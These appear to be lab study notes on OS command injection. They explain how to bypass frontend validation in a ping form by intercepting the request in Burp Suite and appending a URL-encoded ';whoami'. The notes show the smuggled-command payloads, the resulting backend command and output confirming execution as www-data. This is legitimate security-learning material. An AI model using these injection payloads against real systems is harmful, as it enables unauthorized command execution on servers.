# ================================
# 1. Problem
# ================================

Application blocks payload:
127.0.0.1; whoami

Error:
"Match the requested format"

→ Input validation on frontend


# ================================
# 2. Key Concept
# ================================

Frontend validation is NOT secure
It can be bypassed using custom HTTP requests


# ================================
# 3. Exploitation Steps
# ================================

1. Intercept request using Burp Suite
2. Send request to Repeater (CTRL + R)
3. Modify input:
   127.0.0.1 → 127.0.0.1; whoami
4. URL encode payload:
   ; → %3b
5. Send request


# ================================
# 4. Payload Example
# ================================

127.0.0.1%3bwhoami


# ================================
# 5. Backend Execution
# ================================

ping -c 1 127.0.0.1; whoami


# ================================
# 6. Result
# ================================

Pinging 127.0.0.1
www-data

→ Command Injection Successful


# ================================
# 7. Tools
# ================================

- Burp Suite
- OWASP ZAP


# ================================
# 8. Key Takeaways
# ================================

- Frontend validation can be bypassed
- Always test backend directly
- Use intercepting proxy tools
- URL encoding is important
